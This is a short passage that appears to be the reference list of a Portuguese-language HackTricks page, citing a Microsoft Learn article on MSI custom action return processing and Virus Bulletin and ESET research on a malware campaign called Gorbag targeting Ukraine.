- [16] [Microsoft Learn - Opções de processamento de retorno de ações personalizadas](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: Orcs na fronteira (documento técnico)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [Pesquisa da ESET - Gorbag: Orcs na fronteira coletando informações da Ucrânia](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
